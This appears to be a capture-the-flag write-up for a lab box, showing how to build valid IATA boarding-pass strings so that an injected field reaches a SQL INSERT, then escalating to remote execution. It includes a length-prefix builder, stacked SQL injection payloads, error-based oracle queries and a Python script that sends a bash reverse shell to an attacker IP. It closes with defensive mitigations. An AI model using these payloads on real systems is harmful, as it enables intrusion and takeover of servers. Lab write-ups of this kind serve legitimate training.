# Breaking a Strict Length-Prefixed Format to Reach an Injection Sink (BCBP → SQLi → RCE)

## The Core Idea

Lots of applications accept input in a **strict, structured, self-describing
format** before that input ever reaches a backend sink (a SQL query, a shell, a
file write). Examples: IATA boarding passes (BCBP), passport MRZ, EMV/credit-card
TLV, ASN.1/DER, protobuf, ISO-8583 (banking), barcodes/QR payloads, and countless
bespoke binary protocols. The parser validates the structure up front and rejects
anything malformed, so naive injection attempts never even reach the vulnerable
code — they die in the parser with errors like "bad format" or "not hex".

The mistake defenders make: they assume *"if it parses as a valid boarding pass,
the fields inside must be safe"* and then concatenate one of those fields straight
into a SQL statement. The structure validation is **not** input sanitization.

So the attack is two layers:

> **Layer 1 — satisfy the format.** Build a structurally valid message so the
> parser accepts it and hands your controlled field to the backend.
>
> **Layer 2 — inject through the one field that reaches the sink.** Classic
> SQLi / command injection / path traversal, but delivered *inside* a field of a
> format the parser is happy with.

The single most valuable habit this teaches: **when input flows through a strict
format, stop hand-crafting payloads and write a builder that generates valid
structures and auto-maintains every length/checksum field.** The moment lengths
are computed for you, the injection point opens up and you can iterate in seconds.

> **Transferable principle:** structure validation answers "is this well-formed?"
> It never answers "is this safe to concatenate into a query?" Any field inside a
> validated structure is still attacker-controlled and must be treated as untrusted.

---

## Prerequisites Checklist

- [ ] An endpoint accepts a **structured/encoded** input (binary or strict text)
- [ ] The parser enforces format rules (field order, widths, **length prefixes**,
      checksums) and returns **descriptive errors** you can iterate against
- [ ] At least one field's value is **passed through to a sink** (SQL, shell,
      file path, template, etc.)
- [ ] You can send many requests to map the format from error messages
- [ ] (For the DB→RCE finish) the DB role has `COPY ... TO PROGRAM` /
      `pg_execute_server_program` or superuser, or an equivalent command-exec
      primitive

---

## Background — Why Length-Prefixed Formats Fight Back

A **length-prefixed** (a.k.a. TLV-ish) format encodes, for each block, *how long
that block is* right before the block's data. The parser reads the length, then
consumes exactly that many bytes. Nesting is common: an outer length covers an
inner structure that itself contains more length-prefixed sub-fields.

This is why they resist hand editing: **change any field's content and you change
its length, which invalidates the length prefix in front of it — and every
enclosing length prefix above it.** Add one character to a leaf field and you may
have to fix three nested length counters, often in hexadecimal. Miscount by one
and the parser reads your next field's first bytes as a length (hence the
infamous "item N not hex: 'XX'" style errors — the parser landed on letters where
it expected a hex length).

### Worked example: IATA BCBP (the DutyBound case)

A BCBP boarding-pass string looks like one opaque run of characters:

```
M1DOE/JOHN            EABC123 YULFRAAC 0834 226Y001A0025 116>80B1WW6230BAC 0300100
```

It decomposes into:

- **Mandatory section (fixed 60 chars):** format code `M`, number of legs `1`,
  passenger name (20, space-padded), e-ticket indicator, PNR, from/to airports,
  carrier, flight number, date, compartment, seat, check-in sequence, passenger
  status, then a **2-hex "size of the conditional section"** field.
- **Conditional section** (whose length is that 2-hex field):
  - `>` + version, then a **2-hex "unique structured message size"**, then the
    unique sub-fields;
  - a **2-hex "repeated structured message size"**, then the repeated sub-fields;
  - finally the **Airline Individual Use** field (also length-prefixed) — a
    free-text dumping ground that is often logged/stored. **This is the sink.**

Three nested hex length fields. Editing the airline-use field changes its own
length prefix *and* the outer conditional-section length. The practical lesson:
do not do this math by hand.

---

## Step 1 — Map the Format from the Error Messages

Treat the parser as an oracle. Send something minimal and read what it complains
about; each error names the exact rule you violated. On DutyBound:

```
BCBP_ERR_FORMAT_CODE          -> string must start with 'M'
BCBP_ERR_NAME_FORMAT          -> passenger name must be strictly padded
BCBP_ERR_CONDITIONAL_REQUIRED -> the conditional section is missing
item 6 not hex: 'WW'          -> a 2-hex length field was misaligned; parser read 'WW'
```

That last one is the signature of a length-prefix bug: a **missing or
wrong-width field shifted everything**, so the parser landed on `WW` (letters)
where it expected a hex length. The fix was including the passenger-description
field that belongs at the start of the unique block (`>80B1WW...`, the `1`).

Iterate until you get a clean accept (on DutyBound a `200` with an `audit_ref`
and an `eligibility_token` JWT).

> **Tip:** Keep a session if the endpoint needs one. DutyBound required an active
> cart (`POST /cart/add`) or the verify endpoint returned `CART_EMPTY` even
> though the BCBP itself was valid. Don't confuse a *session* error with a
> *format* error.

---

## Step 2 — Build a Generator That Computes the Lengths for You

Stop counting bytes. Encode the field layout once, and compute every length
prefix programmatically. This is the highest-leverage move in the whole attack.

```python
#!/usr/bin/env python3
"""BCBP builder — auto-computes all hex length indicators."""

def pad(value, width, right=False):
    value = str(value)
    if len(value) > width:
        raise ValueError(f"{value!r} longer than width {width}")
    return value.rjust(width) if right else value.ljust(width)

def hex2(n):                      # 2-char uppercase hex length indicator
    if n > 0xFF:
        raise ValueError(f"length {n} does not fit in 2 hex chars")
    return format(n, "02X")

MANDATORY = [
    ("M", 1), ("1", 1), ("DOE/JOHN", 20), ("E", 1), ("ABC123", 7),
    ("YUL", 3), ("FRA", 3), ("AC", 3), ("0834", 5), ("226", 3),
    ("Y", 1), ("001A", 4), ("0025", 5), ("1", 1),
]
UNIQUE_FIELDS   = [("1", 1), ("W", 1), ("W", 1), ("6230", 4), ("B", 1), ("AC", 3)]
REPEATED_FIELDS = [("001", 3)]

def build(airline_individual_use=""):
    mandatory      = "".join(pad(v, w) for v, w in MANDATORY)
    unique         = "".join(pad(v, w) for v, w in UNIQUE_FIELDS)
    repeated       = "".join(pad(v, w) for v, w in REPEATED_FIELDS)
    unique_block   = ">8" + hex2(len(unique)) + unique
    repeated_block = hex2(len(repeated)) + repeated
    aiu_block      = hex2(len(airline_individual_use)) + airline_individual_use
    conditional    = unique_block + repeated_block + aiu_block
    return mandatory + hex2(len(conditional)) + conditional   # outer length last

if __name__ == "__main__":
    import sys
    print(build(sys.argv[1] if len(sys.argv) > 1 else ""))
```

Now injecting is trivial — pass any string as the sink field and all three length
prefixes are recomputed automatically:

```bash
python3 bcbp_build.py            # clean baseline
python3 bcbp_build.py "x'"       # single-quote in the airline-use field
```

> **Order matters:** compute **inner** lengths before **outer** ones. The outer
> "conditional size" must be computed *after* the inner blocks (including your
> payload) are assembled, because it covers them.

---

## Step 3 — Probe the Sink and Read the Query Shape

Send a single quote in the sink field and watch for a backend error. On DutyBound
the airline-use field flowed into a Postgres `INSERT`, and the error leaked the
query verbatim:

```
unterminated quoted string at or near "'02x'')"
LINE 1: ...'YUL', 'FRA', '', '', 84, '02x'')
```

Two critical facts fall out of that leak:

1. **The value is wrapped as `'<hexlen><your-text>'`.** The length prefix (`02`)
   got concatenated *into* the quoted literal, so your payload begins right after
   it. Harmless, but you must account for it.
2. **The row ends with `')`.** This is an `INSERT ... VALUES (...)`, *not* a
   `SELECT` with a `WHERE`. So **boolean `AND` injection does not form valid
   SQL** here — it produces `syntax error at end of input`. You need a
   **stacked query** that closes the string and paren, runs a new statement, and
   comments out the trailing `')`:

```sql
'); <your statement>; --
```

> **Lesson:** always read the leaked/erroring query before choosing an injection
> style. INSERT vs SELECT dictates stacked-query vs boolean/UNION. Guessing wastes
> time.

---

## Step 4 — Verify Your Oracle Before You Rely On It

I initially reached for a **time-based** oracle (`pg_sleep`). It didn't work —
not because the injection failed, but because **the stacked statement's timing
was not reflected in the HTTP response** (the sleep ran without delaying the
reply). Relying on it would have produced false negatives for hours.

Switch to what *is* observable. Stacked-statement **errors did propagate**:

```sql
'); SELECT 1/0; --        -> HTTP 500, "division by zero"   (observable!)
```

So the working oracle was **error-based**: *error/500 = TRUE, clean/200 = FALSE.*
Build conditional checks around a forced error:

```sql
-- 500 (true) if the current role is a member of pg_execute_server_program
'); SELECT CASE WHEN pg_has_role(current_user,'pg_execute_server_program','USAGE')
              THEN 1/0 ELSE 1 END; --

-- 500 (true) if the current role is superuser
'); SELECT CASE WHEN (SELECT usesuper FROM pg_user WHERE usename=current_user)
              THEN 1/0 ELSE 1 END; --
```

> **Lesson (the transferable one):** before trusting *any* blind oracle, confirm
> it with a **known-true** case (`1/0`, which must always error) and a
> **known-false** case (`SELECT 1`, which must always succeed). If the two don't
> produce distinguishable responses, that oracle is useless on this target —
> find another signal (error, timing, content-length, row count, redirect).

---

## Step 5 — Escalate SQLi to RCE (`COPY ... TO PROGRAM`)

With `pg_execute_server_program`/superuser confirmed, PostgreSQL can run OS
commands via `COPY ... TO PROGRAM`:

```sql
'); COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/LHOST/4444 0>&1"'; --
```

Deliver it through the builder. **Build the request in Python, not bash** — the
nested double quotes in `bash -c "..."` get mangled when passed through a shell,
which silently corrupts the BCBP string and throws you back to a format error
(`expected 'M' at offset 0`). Doing everything in one language avoids that:

```python
import requests, urllib3; urllib3.disable_warnings()
from bcbp_build import build

LHOST, LPORT = "10.10.15.163", 4444
BASE = "https://airsnacks.htb"
payload = f"""x'); COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1"'; -- """
raw = build(payload)

s = requests.Session(); s.verify = False
s.post(f"{BASE}/cart/add", json={"sku": "SNK-NUTS"})          # satisfy the session
try:
    s.post(f"{BASE}/checkout/boarding-pass/verify", json={"raw": raw}, timeout=10)
except requests.exceptions.Timeout:
    print("timed out — shell likely connected")                # server blocks on the child
```

The request **hanging/timing out is the success signal**: the server is blocked
waiting on the spawned process while your reverse shell is live on the listener.

---

## Why This Works — the Conditions

| Condition | Why it matters |
|-----------|----------------|
| Input passes through a **strict format** with descriptive errors | lets you reverse the layout and build valid structures that reach the sink |
| A field inside the structure is **concatenated into a sink** unsanitized | turns "valid boarding pass" into SQL/command injection |
| You can generate valid structures **programmatically** (auto lengths) | makes iteration fast enough to actually find and exploit the bug |
| (DB→RCE) role has `COPY ... TO PROGRAM` / superuser | upgrades SQLi to OS command execution |

Remove any one and it fails:
- No descriptive errors → format is much harder (but not impossible) to reverse.
- Field is parameterized/bound → the injection is treated as data, dead end.
- Hand-counting lengths → you give up before reaching the sink (this is the real
  reason many people fail these boxes).
- No command-exec DB privilege → SQLi stays data-only (still often enough to win).

---

## Detection & Defensive Mitigations

**Treat parsed fields as untrusted input.** Structure validation (`is this a
valid BCBP?`) is **not** sanitization. Every field extracted from a structured
input must be validated/escaped before use.

**Use parameterized queries, always.** The entire bug disappears if the
airline-use field is a bound parameter instead of string-concatenated:

```sql
INSERT INTO audit (..., airline_use) VALUES (..., $1)   -- $1 bound, never concatenated
```

**Least privilege on the DB role.** The app's login role should never hold
`pg_execute_server_program` or `SUPERUSER`. That single revocation downgrades a
full RCE to (at worst) data-only SQLi.

**Don't leak queries/errors.** Returning the failing SQL (or any stack detail)
to the client hands the attacker the exact query shape and column layout. Return
generic errors; log details server-side.

**Validate field *content*, not just structure.** Enforce allowlists/charset
limits on free-text fields (the airline-use field should never need quotes,
semicolons, or `COPY`).

---

## Quick Reference

```bash
# 1. Map the format — send minimal input, read the parser errors as an oracle
#    (each error names the rule you broke; "not hex: 'XX'" == length misalignment)

# 2. Build a generator that auto-computes every length prefix (compute inner->outer)
python3 bcbp_build.py            # clean baseline must be accepted (200 / audit_ref)

# 3. Probe the sink; read the leaked query to learn INSERT vs SELECT
python3 bcbp_build.py "x'"       # look for a backend/SQL error

# 4. VERIFY your oracle before trusting it
#    known-true:  '); SELECT 1/0; --      (must error / 500)
#    known-false: '); SELECT 1; --        (must succeed / 200)

# 5. Confirm command-exec privilege, then COPY ... TO PROGRAM for a shell
#    '); SELECT CASE WHEN (SELECT usesuper FROM pg_user
#                          WHERE usename=current_user) THEN 1/0 ELSE 1 END; --
#    '); COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/LHOST/PORT 0>&1"'; --
#    (build & send the request in Python to avoid shell quote mangling;
#     a hanging/timed-out request means the shell connected)
```

**Core takeaways to carry forward:**
1. Any endpoint that parses a strict/encoded format before storing a field is a
   candidate — structure validation is not input sanitization.
2. The gatekeeper is almost always the **length-prefix math**; a generator that
   maintains lengths/checksums for you is what makes these exploitable in
   practice. Compute inner lengths before the outer ones.
3. Parser error messages are a free map of the format — iterate against them.
4. Read the leaked query to pick the injection style (INSERT ⇒ stacked query, not
   boolean `AND`).
5. Never trust a blind oracle until a known-true and known-false case prove it
   distinguishes. Timing isn't always observable; errors often are.
6. Keep payload construction in one language end-to-end to avoid shell quoting
   silently corrupting a byte-exact structure.
